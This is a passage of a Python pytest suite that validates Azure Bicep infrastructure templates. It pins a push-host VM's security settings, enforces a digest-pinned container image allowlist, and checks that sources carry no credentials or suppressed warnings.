        assert found >= 0, f"push host cloud-init runcmd drifted: {line.strip()!r} missing or out of order"
        pos = found + len(line)
    m = CREDENTIAL_VALUE.search(text)
    assert not m, f"push host cloud-init carries a credential-shaped value: {m.group(0) if m else ''}"
    digest = hashlib.sha256(text.encode()).hexdigest()
    assert digest == PUSH_HOST_CLOUD_INIT_SHA256, (
        f"push host cloud-init bytes drifted: sha256 {digest} != {PUSH_HOST_CLOUD_INIT_SHA256} (re-pin in review)")


def _check_push_host(main: dict) -> None:
    """The push host: one VM, alone with its one NIC in its module (plus the push identity lookup).
    The NIC has exactly one private IP configuration in snet-build (wired by name) and no public
    IP; the VM has exactly the pinned properties: password login off, the SSH public key from
    main's default-less parameter, Trusted Launch with Secure Boot and vTPM, encryption at host,
    the OS image pinned by version, that NIC, and (fix round 1, S-M1) the pinned first-boot
    cloud-init as customData. Created after both egress layers (firewall, DNS policy), the
    identities module and (R10) the flow log."""
    vms = _tree_all(main, "Microsoft.Compute/virtualMachines")
    assert len(vms) == 1, f"expected one VM in the tree (the push host), got {len(vms)}"
    vm, tpl, deployment = vms[0]
    assert deployment is not None and _passed_literal(deployment, vm["name"]) == PUSH_HOST_VM, (
        f"push host name drifted: {vm['name']}")
    passed = {k: v.get("value") for k, v in deployment["properties"]["parameters"].items()}

    # The NIC: no public IP, checked ahead of the exact shape.
    nics = _tree_all(main, "Microsoft.Network/networkInterfaces")
    for nic, _, _ in nics:
        for ipc in (nic.get("properties") or {}).get("ipConfigurations") or []:
            assert "publicIPAddress" not in (ipc.get("properties") or {}), (
                f"push host NIC carries a public IP: {ipc['properties']['publicIPAddress']}")
    assert len(nics) == 1 and nics[0][1] is tpl, f"NICs drifted: {[(n['name'], t is tpl) for n, t, _ in nics]}"
    nic = nics[0][0]
    assert nic["name"] == "[format('nic-{0}', parameters('name'))]", f"push host NIC name drifted: {nic['name']}"
    assert set(nic) <= {"type", "apiVersion", "name", "location", "tags", "properties"}, f"push host NIC drifted: {sorted(nic)}"
    assert nic["properties"] == EXPECTED_PUSH_HOST_NIC_PROPERTIES, f"push host NIC drifted: {nic['properties']}"
    _check_subnet_wiring(main, passed.get("subnetId", ""), BUILD_SUBNET_NAME, "push host")

    # The VM: the load-bearing pins first (clear messages), then the exact property set.
    p = vm.get("properties") or {}
    os_profile = p.get("osProfile") or {}
    linux = os_profile.get("linuxConfiguration") or {}
    assert linux.get("disablePasswordAuthentication") is True and "adminPassword" not in os_profile, (
        f"push host allows password login: {linux.get('disablePasswordAuthentication')!r}")
    version = ((p.get("storageProfile") or {}).get("imageReference") or {}).get("version")
    assert isinstance(version, str) and PINNED_IMAGE_VERSION.fullmatch(version), (
        f"push host OS image is not pinned by version: {version!r}")
    assert p.get("securityProfile") == PUSH_HOST_SECURITY, f"push host security profile drifted: {p.get('securityProfile')}"
    custom_data = os_profile.get("customData")
    assert custom_data, "push host has no cloud-init customData"
    try:
        resolved = _arm_eval(custom_data, tpl.get("variables", {}), {})
    except AssertionError:
        raise AssertionError(f"push host customData is not a resolvable literal: {custom_data}") from None
    assert isinstance(resolved, str), f"push host customData is not a string: {resolved!r}"
    _check_cloud_init(resolved)
    p = copy.deepcopy(p)
    p["osProfile"]["customData"] = PUSH_HOST_CLOUD_INIT
    assert p == EXPECTED_PUSH_HOST_VM_PROPERTIES, f"push host VM drifted: {p}"
    assert set(vm) <= {"type", "apiVersion", "name", "location", "tags", "identity", "properties", "dependsOn"}, (
        f"push host VM drifted: {sorted(vm)}")
    assert vm.get("identity") == EXPECTED_PUSH_HOST_IDENTITY, f"push host identity drifted: {vm.get('identity')}"
    assert _resolve_main_var(main, passed.get("identityName", "")) == PUSH_IDENTITY_NAME, (
        f"push host identity is not the push identity: {passed.get('identityName')}")
    lookups = [r for r in _resources(tpl) if r.get("existing")]
    assert lookups == [{"existing": True, "type": "Microsoft.ManagedIdentity/userAssignedIdentities",
                        "apiVersion": "2023-01-31", "name": "[parameters('identityName')]"}], (
        f"push host identity lookup drifted: {lookups}")
    assert passed.get("adminUsername") == PUSH_HOST_ADMIN, f"push host admin user drifted: {passed.get('adminUsername')}"
    # The SSH public key: main's parameter, unchanged, without a default (no key material in the tree).
    assert passed.get("sshPublicKey") == "[parameters('pushHostSshPublicKey')]", (
        f"push host SSH key is not main's parameter: {passed.get('sshPublicKey')}")
    decl = main.get("parameters", {}).get("pushHostSshPublicKey", {})
    assert decl.get("type") == "string" and "defaultValue" not in decl, f"push host SSH key parameter drifted: {decl}"
    types = sorted(r["type"] for r in _resources(tpl) if not r.get("existing"))
    assert types == ["Microsoft.Compute/virtualMachines", "Microsoft.Network/networkInterfaces"], (
        f"push host module drifted: {types}")

    # Ordering in main: after both egress layers, the identities module and (fix round 1, R10)
    # the flow log, so the NIC's join to snet-build does not race the other VNet operations.
    main_symbols = {id(r): k for k, r in main["resources"].items()}
    identities = next(d for r, _, d in _tree(main) if r["type"] == "Microsoft.ManagedIdentity/userAssignedIdentities"
                      and not r.get("existing"))
    for dep, what in ((_tree_one(main, "Microsoft.Network/azureFirewalls")[2], "the firewall"),
                      (_tree_one(main, "Microsoft.Network/dnsResolverPolicies")[2], "the DNS policy"),
                      (identities, "the identities module"),
                      (_tree_one(main, "Microsoft.Network/networkWatchers/flowLogs")[2], "the flow log")):
        assert main_symbols[id(dep)] in deployment.get("dependsOn", []), f"push host is not ordered after {what}"


# DEFERRED: AB#66 (R2, CR1, R6)
def _image_ref_values(node, key: str | None = None):
    """Every value under an IMAGE_KEYS key, whatever its shape, and every string naming a sha256
    digest after `@`. AB#36: a value under an `image` key that is not a string (an object or a list
    holding a tag, a number, a null) is yielded as it is, so the caller fails it closed instead of
    reading only the strings inside it, or nothing."""
    if (key or "").casefold() in IMAGE_KEYS:
        yield node
    elif isinstance(node, dict):
        for k, v in node.items():
            yield from _image_ref_values(v, k)
    elif isinstance(node, list):
        for v in node:
            yield from _image_ref_values(v, key)
    elif isinstance(node, str) and "@sha256:" in node.lower():
        yield node


def _arm_expression(value) -> str | None:
    """The body of an ARM expression string (`[...]`, not the `[[` literal escape), else None."""
    if isinstance(value, str) and value.startswith("[") and value.endswith("]") and not value.startswith("[["):
        return value[1:-1]
    return None


def _arm_functions(body: str) -> list[str]:
    """The functions an expression body calls, lower case (string literals are not looked into)."""
    return [m.group(1).lower() for m in _ARM_FUNCTION_CALL.finditer(_ARM_STRING_LITERAL.sub("''", body))]


def _plain_arm_expression(body: str) -> bool:
    """True if the expression calls only ACA_EXPRESSION_FUNCTIONS, and json() only on a number."""
    functions = _arm_functions(body)
    return set(functions) <= ACA_EXPRESSION_FUNCTIONS and functions.count("json") == len(_ARM_JSON_NUMBER.findall(body))


# The functions _arm_eval evaluates: a value an ACA expression follows may use these and no other.
_ARM_EVAL_FUNCTIONS = frozenset({"variables", "parameters", "format", "concat", "createarray"})


def _arm_references(body: str, where: str) -> list[tuple[str, str]]:
    """Fix round 3 (rule 3): every variables()/parameters() call in the expression, as (function,
    name). Each must name a literal identifier; any other call shape (`$fxv#0`, a computed name,
    a nested call) fails closed."""
    literals = [m.span() for m in _ARM_STRING_LITERAL.finditer(body)]
    refs = [(m.group(1).lower(), m.group(2)) for m in _ARM_NAMED_REFERENCE.finditer(body)
            if not any(a <= m.start() < b for a, b in literals)]
    calls = [f for f in _arm_functions(body) if f in ("variables", "parameters")]
    assert len(refs) == len(calls), f"unfollowable variables()/parameters() reference in {where} (fails closed): [{body}]"
    return refs


def _arm_expressions_in(node) -> list[str]:
    """Every ARM expression string in a JSON value."""
    if isinstance(node, dict):
        return [e for v in node.values() for e in _arm_expressions_in(v)]
    if isinstance(node, list):
        return [e for v in node for e in _arm_expressions_in(v)]
    return [node] if _arm_expression(node) is not None else []


def _arm_follow(value, variables: dict, where: str, *, with_parameters: bool = False, seen: tuple = ()):
    """Fix round 3 (rule 3): check that _arm_eval can follow `value` without trusting anything it
    cannot see: every expression in it (and in every variable it reaches, recursively) calls only
    _ARM_EVAL_FUNCTIONS and names its variables and parameters literally. Returns the parameter
    names reached, or (with_parameters) every (function, name) reference reached."""
    found: set = set()
    for expr in _arm_expressions_in(value):
        body = _arm_expression(expr)
        assert set(_arm_functions(body)) <= _ARM_EVAL_FUNCTIONS, f"unresolvable expression in {where} (fails closed): {expr}"
        for fn, arg in _arm_references(body, where):
            if with_parameters:
                found.add((fn, arg))
            elif fn == "parameters":
                found.add(arg)
            if fn == "variables":
                assert arg in variables and arg not in seen, f"unresolvable expression in {where}: variables('{arg}')"
                found |= _arm_follow(variables[arg], variables, where, with_parameters=with_parameters, seen=seen + (arg,))
    return found


def _arm_single_call(body: str, fn: str) -> str | None:
    """If the expression body is exactly one call of `fn` (case-insensitive), its argument text;
    else None. String literals (with '' escapes) are skipped when matching parentheses."""
    m = re.match(rf"{fn}\(", body, re.I)
    if not m:
        return None
    depth, i, in_string = 1, m.end(), False
    while i < len(body):
        c = body[i]
        if in_string:
            if c == "'" and body.startswith("''", i):
                i += 1
            elif c == "'":
                in_string = False
        elif c == "'":
            in_string = True
        elif c == "(":
            depth += 1
        elif c == ")":
            depth -= 1
            if depth == 0:
                return body[m.end():i] if i == len(body) - 1 else None
        i += 1
    return None


def _is_image_shaped(piece: str) -> bool:
    """IMAGE_SHAPED (case-insensitive), unless the piece is an ARM resource type name of a pinned
    provider namespace (fix round 2, reviewer N6)."""
    if not IMAGE_SHAPED.match(piece):
        return False
    m = _ARM_TYPE_NAME.fullmatch(piece)
    return not (m and m.group(1).lower() in ARM_PROVIDER_NAMESPACES)


def _literal_params(template: dict, deployment: dict | None) -> dict:
    """The literal values a template's parameters get: what its deployment passes, or (main) the
    literal defaults."""
    if deployment is None:
        return {k: v["defaultValue"] for k, v in (template.get("parameters") or {}).items()
                if isinstance(v.get("defaultValue"), str) and _arm_expression(v["defaultValue"]) is None}
    return {k: v.get("value") for k, v in deployment["properties"]["parameters"].items()
            if isinstance(v.get("value"), str) and _arm_expression(v["value"]) is None}


def _aca_image_refs(resource: dict, tpl: dict | None = None, deployment: dict | None = None,
                    outer: tuple[dict, dict] | None = None, path_allowed=_aca_expression_path_allowed) -> list[str]:
    """Fix round 3 (operator decision 2026-10-21): the allowlist-by-construction contract on one
    Microsoft.App resource, rules 1-5 above ACA_EXPRESSION_ALLOWLIST. Returns every image
    reference in it, resolved to a literal (the caller checks each against catalogue/images.json);
    a violation is an AssertionError naming the path.

    `tpl` is the resource's template, `deployment` the deployment holding it and `outer` the
    passing template with its literal parameters. A what-if payload passes none of them: it is
    already resolved, so any expression in it fails. `path_allowed` is the expression-path matcher
    (the mutation test swaps in a deliberately wrong one to show the real one is load-bearing)."""
    rtype, name = str(resource.get("type", "")), resource.get("name")
    variables = (tpl or {}).get("variables") or {}
    declared = (tpl or {}).get("parameters") or {}
    passed = ((deployment or {}).get("properties") or {}).get("parameters") or {}
    outer_tpl, outer_params = outer or ({}, {})
    outer_vars = outer_tpl.get("variables") or {}
    refs: list[str] = []

    def at(path: tuple) -> str:
        return f"{name} at {_aca_path_text(path) or '<resource>'}"

    def keys(node: dict, path: tuple) -> None:
        """Rule 1."""
        seen: dict[str, str] = {}
        for k in node:
            assert isinstance(k, str) and k.isascii(), f"non-ASCII key in {at(path)}: {k!r}"
            assert _arm_expression(k) is None, f"expression-valued key in {name}: {k}"
            assert ACA_KEY.fullmatch(k), f"non-identifier key in {at(path)}: {k!r}"
            assert k.casefold() not in seen, (
                f"duplicate key in {at(path)}: {seen[k.casefold()]!r} and {k!r} are equal after case-folding")
            seen[k.casefold()] = k

    def image(value, path: tuple, followed: bool) -> None:
        """Rule 4: a value under an `image` key, resolved, is a literal string (checked by the caller)."""
        if isinstance(value, str) and _arm_expression(value) is not None:
            assert not followed, f"expression inside a followed value in {at(path)} (fails closed): {value}"
            value = expression(value, path)
        assert isinstance(value, str) and _arm_expression(value) is None, f"image in {at(path)} is not a literal string: {value!r}"
        refs.append(value)

    def scan(node, path: tuple, followed: bool = False) -> None:
        """Rules 1, 2, 4 and 5 over the resource, or (followed) over a value an expression resolved
        to, in which no expression may remain."""
        if isinstance(node, dict):
            keys(node, path)
            for k, v in node.items():
                sub = path + (k.casefold(),)
                image(v, sub, followed) if k.casefold() in IMAGE_KEYS else scan(v, sub, followed)
        elif isinstance(node, list):
            for v in node:
                scan(v, path + (_ITEM,), followed)
        elif isinstance(node, str):
            if _arm_expression(node) is None:
                if "@sha256:" in node.lower() or _is_image_shaped(node):
                    refs.append(node)
            else:
                assert not followed, f"expression inside a followed value in {at(path)} (fails closed): {node}"
                scan(expression(node, path), path, followed=True)

    def expression(value: str, path: tuple):
        """Rules 2 and 3: an expression at an allowlisted path, followed to the literal it is."""
        assert tpl is not None, f"unresolved expression in the what-if payload of {at(path)}: {value}"
        assert path_allowed(rtype, path), (
            f"expression at a non-allowlisted path in {name}: {_aca_path_text(path)} = {value}")
        body = _arm_expression(value)
        assert _plain_arm_expression(body), f"unresolvable expression in {at(path)} (fails closed): {value}"
        references = _arm_references(body, at(path))
        if "json" in _arm_functions(body):
            assert _ARM_JSON_NUMBER.fullmatch(body), f"unresolvable expression in {at(path)} (fails closed): {value}"
            return json.loads(_ARM_STRING_LITERAL.search(body).group(1))
        m = re.fullmatch(r"parameters\('([A-Za-z_]\w*)'\)", body, re.I)
        if m and module_output(m.group(1), path):
            return None
        wanted = {arg for fn, arg in references if fn == "parameters"}
        for fn, arg in references:
            if fn == "variables":
                assert arg in variables, f"unresolvable expression in {at(path)}: variables('{arg}') is not declared"
                wanted |= _arm_follow(variables[arg], variables, f"variables('{arg}') of {at(path)}")
        params = {arg: parameter(arg, path) for arg in sorted(wanted)}
        try:
            return _arm_eval(value, variables, params)
        except AssertionError:
            raise AssertionError(f"unresolvable expression in {at(path)} (fails closed): {value}") from None

    def parameter(arg: str, path: tuple):
        """A parameter's value: passed as a literal or as an expression the passing template
        resolves, else (unpassed) a literal default. Anything else fails closed. Fix round 2 (S1):
        ARM binds a passed name to the parameter case-insensitively, so a passed name equal to
        `arg` after case-folding but spelled otherwise is not "unpassed": it fails closed rather
        than fall through to the default."""
        respelled = sorted(k for k in passed if k != arg and k.casefold() == arg.casefold())
        assert not respelled, (
            f"parameters('{arg}') of {at(path)} is passed as {respelled}, spelled otherwise (fails closed)")
        if arg in passed:
            assert "value" in passed[arg], f"parameters('{arg}') of {at(path)} is not passed a value: {passed[arg]}"
            value = passed[arg]["value"]
            where = f"the value main passes to parameters('{arg}') of {at(path)}"
            for fn, ref in _arm_follow(value, outer_vars, where, with_parameters=True):
                assert fn == "variables" or ref in outer_params, (
                    f"unresolvable expression in {where} (fails closed): parameters('{ref}') is not a literal")
            try:
                return _arm_eval(value, outer_vars, outer_params)
            except AssertionError:
                raise AssertionError(f"unresolvable expression in {where} (fails closed): {value}") from None
        assert arg in declared and "defaultValue" in declared[arg], f"parameters('{arg}') of {at(path)} has no value"
        default = declared[arg]["defaultValue"]
        assert not _arm_expressions_in(default), f"parameters('{arg}') of {at(path)} has an expression default (fails closed)"
        return default

    def module_output(arg: str, path: tuple) -> bool:
        """Rule 3's one exception: at a path whose allowlist entry names a resource type, a
        parameter passed exactly a module output whose declared value is one resourceId() call of
        that type (a resource id string). False if the parameter is not passed a module output."""
        value = (passed.get(arg) or {}).get("value")
        m = _ARM_MODULE_OUTPUT.fullmatch(value) if isinstance(value, str) else None
        if not m:
            return False
        rid_type = ACA_EXPRESSION_PATHS.get((rtype.casefold(), path))
        assert rid_type, (f"parameters('{arg}') of {at(path)} is passed a module output, allowlisted only at a "
                          f"resource-id path (fails closed): {value}")
        resources = outer_tpl.get("resources")
        module = resources.get(m.group(1)) if isinstance(resources, dict) else None
        output = (((_nested(module) if module else None) or {}).get("outputs") or {}).get(m.group(2)) or {}
        args = _arm_single_call(_arm_expression(output.get("value")) or "", "resourceId")
        assert output.get("type") == "string" and args is not None and re.match(
            rf"\s*'{re.escape(rid_type)}'\s*(?:,|$)", args, re.I), (
            f"parameters('{arg}') of {at(path)} is passed module output {m.group(1)}.{m.group(2)}, which is not "
            f"one resourceId('{rid_type}', ...) (fails closed): {output.get('value')!r}")
        return True

    scan(resource, ())
    return refs


def _check_image_ref(ref, allowlist) -> None:
    """One resolved container image reference: `<registry>/<path>@sha256:<digest>`, listed as a
    registry entry on catalogue/images.json (matched like admission matches it). Anything that is
    not a string fails closed (AB#36)."""
    assert isinstance(ref, str), f"image reference is not a string: {ref!r}"
    try:
        parsed = image_allowlist.parse_image_ref(ref)
    except ValueError:
        raise AssertionError(f"image reference is not pinned by digest: {ref}") from None
    registry = parsed.repository[0] if parsed.repository else None
    assert registry and str(ref).startswith(f"{registry}/"), f"image reference names no registry: {ref}"
    entry = allowlist.match(parsed)
    assert entry is not None and not entry.local, f"image reference is not on catalogue/images.json: {ref}"


def _check_image_allowlist(main: dict, path_allowed=_aca_expression_path_allowed) -> None:
    """R-IMAGE-ALLOWLIST (#28) on the deployed tree: every container image reference anywhere in it
    is a registry@sha256 digest that catalogue/images.json lists. Outside Microsoft.App resources:
    any `image` field and any string naming an @sha256 digest, resolved through the template's
    variables and the literals its deployment passes. In every Microsoft.App resource (fix round 3,
    replacing the round-1/2 scan): the allowlist by construction, rules 1-5 above
    ACA_EXPRESSION_ALLOWLIST (ASCII identifier keys, unique after case-folding; every expression at a pinned
    path, followed fail-closed; every `image` value a listed literal digest; image-shaped literals
    under any key). A tag, a bare or registry-less reference, an unlisted digest, an expression off
    the allowlist or one the contract cannot follow fails, and so does (AB#36) a value under an
    `image` key that is not a string, and (fix round 2, S3) any declaration or reference of a type
    not on IMAGE_REVIEWED_TYPES. The tree must reference at least one image (the probe job's).
    The check looks variables and parameters up by their exact spelling, so (fix round 2, S6) it
    ends by running _check_case_folded_names, which makes that lookup the one ARM makes. The one
    VM is on IMAGE_REVIEWED_TYPES only through its exact property set, so (fix round 3, S11) it
    then runs _check_push_host, which pins that set (userData, a gallery application or a changed
    cloud-init cannot run a container past this check). Both run last so that each rule above
    still fails with its own message. `path_allowed`: see _aca_image_refs."""
    allowlist = image_allowlist.parse_image_allowlist(IMAGE_ALLOWLIST_FILE.read_text())
    # Each deployment resource -> (the template it sits in, that template's own deployment).
    parents = {id(r): (tpl, deployment) for r, tpl, deployment in _tree(main) if _nested(r) is not None}
    found = []
    for r, tpl, deployment in _tree(main):
        assert str(r.get("type", "")).casefold() in IMAGE_REVIEWED_TYPES, (
            f"resource type not reviewed for container images: {r.get('type')} {r.get('name')}")
        if str(r.get("type", "")).casefold().startswith("microsoft.app/"):
            outer = None
            if deployment is not None:
                outer_tpl, outer_deployment = parents[id(deployment)]
                outer = (outer_tpl, _literal_params(outer_tpl, outer_deployment))
            for ref in _aca_image_refs(r, tpl, deployment, outer, path_allowed):
                _check_image_ref(ref, allowlist)
                found.append(ref)
            continue
        view = r
        if _nested(r) is not None:
            view = copy.deepcopy(r)
            del view["properties"]["template"]
        params = {}
        if deployment is not None:
            params = {k: v.get("value") for k, v in deployment["properties"]["parameters"].items()
                      if isinstance(v.get("value"), str) and not v["value"].startswith("[")}
        for value in _image_ref_values(view):
            try:
                ref = _arm_eval(value, tpl.get("variables", {}), params)
            except AssertionError:
                raise AssertionError(f"image reference is not a resolvable literal: {value}") from None
            _check_image_ref(ref, allowlist)
            found.append(ref)
    _check_case_folded_names(main)
    _check_push_host(main)
    assert found, "no container image reference found in the tree (the probe job references one)"


TREE_CHECKS = {
    "deployments_inline": _check_deployments_inline,
    "diagnostics": _check_diagnostics,
    "no_child_security_rules": _check_no_child_security_rules,
    "resource_inventory": _check_resource_inventory,
    "role_assignments": _check_role_assignments,
    "network": _check_network,
    "environment": _check_environment,
    "gateway_ingress": _check_gateway_ingress,
    "gateway_dns": _check_gateway_dns,
    "registry": _check_registry,
    "private_link": _check_private_link,
    "workspace": _check_workspace,
    "identities": _check_identities,
    "credentials": _check_credentials,
    "placement": _check_placement,
    # WI#16
    "routes": _check_routes,
    "firewall": _check_firewall,
    "dns_policy": _check_dns_policy,
    "flow_logs": _check_flow_logs,
    "probe_job": _check_probe_job,
    # WI#27
    "push_host": _check_push_host,
    "image_allowlist": _check_image_allowlist,
    # AB#36
    "case_folded_names": _check_case_folded_names,
}


# --------------------------------------------------------------------------- source contract
# Properties that live in the Bicep sources, not in the compiled JSON. Each check takes a
# main.bicep path and reads main's source closure (every file it reaches through `module` and
# `import`, wherever it lives) plus every .bicep file beside it.


def _bicep_sources(main: Path) -> list[Path]:
    return sorted(set(_source_closure(main)) | {p.resolve() for p in main.parent.rglob("*.bicep")})


def _check_no_suppression(main: Path) -> None:
    """Warnings fail the build, so nothing may silence them: no `#disable-next-line` or
    `#disable-diagnostics` directive in any source, and no bicepconfig.json in any directory
    Bicep searches for one (each source's directory and all of its parents)."""
    for path in _bicep_sources(main):
        m = re.search(r"#disable-(?:next-line|diagnostics)\b", path.read_text())
        assert not m, f"suppresses diagnostics: {path.name}: {m.group(0) if m else ''}"
        for directory in (path.parent, *path.parent.parents):
            assert not (directory / "bicepconfig.json").exists(), (
                f"bicepconfig.json can silence diagnostics: {directory / 'bicepconfig.json'}")


def _check_region_literals(main: Path) -> None:
    """Mini region guard: placement literals live in main's constants.bicep only."""
    literals = [_const("location"), _const("resourceGroupName")]
    for path in _bicep_sources(main):
        if path == (main.parent / "constants.bicep").resolve():
            continue
        code = _strip_comments(path.read_text())
        for lit in literals:
            assert lit.lower() not in code.lower(), f"{path.name}: hardcodes {lit!r}"
        assert not re.search(r"\b(resourceGroup|deployment)\(\)\.location", code), f"{path.name}: defaults location"
        assert not re.search(r"\blocation:\s*'", code), f"{path.name}: literal location"
        assert not re.search(r"^\s*param\s+location\b", code, re.M), f"{path.name}: location must not be a param"


def _check_source_credentials(main: Path) -> None:
    """No list*() call, secure parameter or credential-shaped property in any source."""
    for path in _bicep_sources(main):
        # The exceptions: shared-key access switched OFF on the flow-log storage (WI#16), and
        # password login switched OFF on the push host (WI#27).
        code = _strip_comments(path.read_text()).replace("allowSharedKeyAccess: false\n", "\n").replace(
            "disablePasswordAuthentication: true\n", "\n")
        assert not re.search(r"\blist[A-Za-z]*\(", code), f"{path.name}: calls a list*() key/secret function"
        assert "@secure" not in code, f"{path.name}: declares a secure (secret) parameter"
        assert not re.search(r"sharedKey|connectionString|password|accountKey|clientSecret|customerId|"
                             r"instrumentationKey", code, re.I), f"{path.name}: credential-shaped property"


def _check_source_images(main: Path) -> None:
    """Fix round 1 (R4): in EVERY Bicep source (main's closure and every .bicep beside it under
    infra/, referenced or not), every image literal is an allowlisted registry digest: each
    `image:` property's string literal (or the literal of the same-file variable it names), each
    literal naming an @sha256 digest, and each literal that starts with a registry-shaped
    reference (IMAGE_SHAPED). An unreferenced module holding a tag therefore fails too, which the
    compiled-tree check (_check_image_allowlist) cannot see. Authoring discipline on top of the
    tree check, like the region-literal lint: it does not replace it. Fix round 2 (reviewer N6):
    case-insensitive like the tree scan (hosts, the `image:` property, `@sha256:`); only an ARM
    resource type name of a pinned provider namespace is not registry-shaped. Fix round 3: it reads
    quoted literals only, so a reference built by interpolation, loaded from a file or returned by
    a user-defined function passes it; the compiled-tree check (_check_image_allowlist) is the control."""
    string = re.compile(r"'((?:[^'\\\n]|\\.)*)'")
    image_property = re.compile(r"^\s*image:\s*(?:'((?:[^'\\\n]|\\.)*)'|([A-Za-z_]\w*))\s*$", re.M | re.I)
    allowlist = image_allowlist.parse_image_allowlist(IMAGE_ALLOWLIST_FILE.read_text())
    for path in _bicep_sources(main):
        code = _strip_comments(path.read_text())
        refs = []
        for m in image_property.finditer(code):
            if m.group(1) is not None:
                refs.append(m.group(1))
                continue
            var = re.search(rf"^\s*var\s+{re.escape(m.group(2))}\s*=\s*'((?:[^'\\\n]|\\.)*)'\s*$", code, re.M)
            if var:
                refs.append(var.group(1))
        refs += [lit for lit in string.findall(code) if "@sha256:" in lit.lower() or _is_image_shaped(lit)]
        for ref in dict.fromkeys(refs):
            try:
                _check_image_ref(ref, allowlist)
            except AssertionError as e:
                raise AssertionError(f"{path.name}: {e}") from None


SOURCE_CHECKS = {
    "no_suppression": _check_no_suppression,
    "region_literals": _check_region_literals,
    "source_credentials": _check_source_credentials,
    # WI#27 fix round 1 (R4)
    "source_images": _check_source_images,
}


# --------------------------------------------------------------------------- build


def test_templates_exist():
    names = {t.relative_to(INFRA).as_posix() for t in TEMPLATES}
    assert {"main.bicep", "constants.bicep", "modules/network.bicep",
            "modules/containerAppsEnv.bicep", "modules/acr.bicep",
            "modules/logAnalytics.bicep", "modules/identities.bicep", "modules/gatewayDns.bicep",
            "modules/firewall.bicep", "modules/dnsPolicy.bicep", "modules/flowLogStorage.bicep",
            "modules/flowLogs.bicep", "modules/probeJob.bicep", "modules/pushHost.bicep"} <= names


@pytest.mark.parametrize("template", TEMPLATES, ids=lambda t: t.relative_to(INFRA).as_posix())
def test_bicep_build_is_clean(template):
    """Compile-only: every template compiles without a warning. The compiled template is not
    returned (_diagnostics), so nothing can be asserted on a module compiled on its own."""
    diagnostics = _diagnostics(template)
    assert not re.search(r"\b(Warning|Error)\b", diagnostics), diagnostics


def test_bicep_cli_is_the_pinned_version():
    """The deployments apiVersion Bicep emits and the linter codes in MUTATION_WARNINGS depend on
    the Bicep version, so the suite pins it; an upgrade is a deliberate re-pin, not drift."""
    got = _bicep_version()
    assert got == BICEP_VERSION, (
        f"Bicep CLI {got} is not the pinned {BICEP_VERSION}. Re-pin deliberately: compile infra/main.bicep "
        f"with both versions and review the diff, then update BICEP_VERSION, "
        f"EXPECTED_API_VERSIONS['Microsoft.Resources/deployments'] and MUTATION_WARNINGS together.")


def test_diagnostics_are_not_suppressed():
    _check_no_suppression(MAIN)


def test_build_refuses_a_module_file(tmp_path):
    """_build compiles main.bicep trees only: a module file, even one copied to a file named
    main.bicep, is refused, so no property can be read off a module compiled in isolation."""
    scratch = tmp_path / "infra"
    shutil.copytree(INFRA, scratch)
    with pytest.raises(ValueError, match=r"compiles main\.bicep trees only"):
        _build(scratch / "modules" / "acr.bicep")
    shutil.copyfile(scratch / "modules" / "acr.bicep", scratch / "modules" / "main.bicep")
    with pytest.raises(ValueError, match=r"is not a subscription-scope main template"):
        _build(scratch / "modules" / "main.bicep")


@pytest.mark.parametrize("text, message", [
    ('{"resources": {"job": {"image": "a"}, "job": {"image": "b"}}}', r"duplicate key 'job'"),
    ('{"parameters": {}, "parameters": {"x": {}}}', r"duplicate key 'parameters'"),
    ('{"cpu": NaN}', r"not plain JSON: NaN"),
    ('{"cpu": -Infinity}', r"not plain JSON: -Infinity"),
])
def test_compiled_json_with_a_duplicate_key_or_a_constant_is_refused(text, message):
    """AB#36: the compiled template is parsed without last-wins on a duplicate key (json.loads
    keeps the last of two, another reader may keep the first) and without NaN/Infinity."""
    with pytest.raises(AssertionError, match=message):
        _load_compiled_json(text)
    assert _load_compiled_json('{"a": {"b": 1}, "c": [{"b": 2}]}') == {"a": {"b": 1}, "c": [{"b": 2}]}


_SUBSCRIPTION_SCHEMA = '"$schema": "https://schema.management.azure.com/schemas/2018-05-01/subscriptionDeploymentTemplate.json#"'


@pytest.mark.parametrize("body, message", [
    ('"a": 1, "a": 2', r"duplicate key 'a'"),
    ('"resources": {"job": {"image": "x", "image": "y"}}', r"duplicate key 'image'"),
    ('"cpu": NaN', r"not plain JSON: NaN"),
])
def test_build_parses_the_compiled_json_strictly(body, message, tmp_path, monkeypatch):
    """AB#36 fix round 2 (R1): _build itself parses through _load_compiled_json, not only the
    loader's unit tests. Bicep cannot emit a duplicate key, so the compiler's process is stubbed
    (fix round 3, S12: `subprocess.run` is replaced for this test, so no stub CLI file is planted
    and the test needs no template-access exemption) and prints one; a _build that parsed with
    plain json.loads would return the last-wins tree instead of failing. The control shows the
    stub is the compile _build ran, on the file it was given."""
    out: dict[str, str] = {}
    calls: list[list[str]] = []

    def compiled(argv, **kwargs):
        calls.append(list(argv))
        return subprocess.CompletedProcess(argv, 0, stdout=out["text"], stderr="")

    monkeypatch.setattr(subprocess, "run", compiled)
    for case in ("control", "strict"):
        (tmp_path / case).mkdir()
        (tmp_path / case / "main.bicep").write_text("")
    out["text"] = "{" + _SUBSCRIPTION_SCHEMA + ', "a": [1]}'
    tpl, diagnostics = _build(tmp_path / "control" / "main.bicep")
    assert tpl == json.loads(out["text"]) and not diagnostics
    assert len(calls) == 1 and calls[0][-2:] == [str(tmp_path / "control" / "main.bicep"), "--stdout"], calls
    out["text"] = "{" + _SUBSCRIPTION_SCHEMA + ", " + body + "}"
    with pytest.raises(AssertionError, match=message):
        _build(tmp_path / "strict" / "main.bicep")
    assert len(calls) == 2, calls


@pytest.mark.parametrize("expr", [
    "[format('{1}', 'a')]",                       # an index past the arguments (was an IndexError)
    "[format('{0}-{2}', 'a', 'b')]",
    "[format('{0:N}', 'a')]",                     # a .NET format item, left unformatted before
    "[format('{0,5}', 'a')]",
    "[format('{{0}}', 'a')]",                     # a `{{` escape, read as a placeholder before
    "[format('{0}}', 'a')]",
    "[format(createArray('a'), 'b')]",            # a format string that is not a string
    "[format('{0}', createArray('a'))]",          # an argument that is neither string nor integer
    "[format()]",
    "[format('{٠}', 'a')]",                       # fix round 2 (S4): a non-ASCII digit index
    "[format('{０}', 'a')]",                      # (Arabic-Indic, fullwidth), read as 0 before
    "[format('a{١}', 'x', 'y')]",
])
def test_arm_eval_fails_closed_on_a_format_it_cannot_evaluate(expr):
    """AB#36 (R-LOW-5): every format() _arm_eval cannot evaluate exactly is an AssertionError,
    the error every caller turns into a fail-closed message, never an IndexError or a wrong value."""
    with pytest.raises(AssertionError, match=r"unresolvable expression"):
        _arm_eval(expr, {}, {})
    assert _arm_eval("[format('{0}/{1}-{0}', 'a', parameters('n'))]", {}, {"n": "b"}) == "a/b-a"



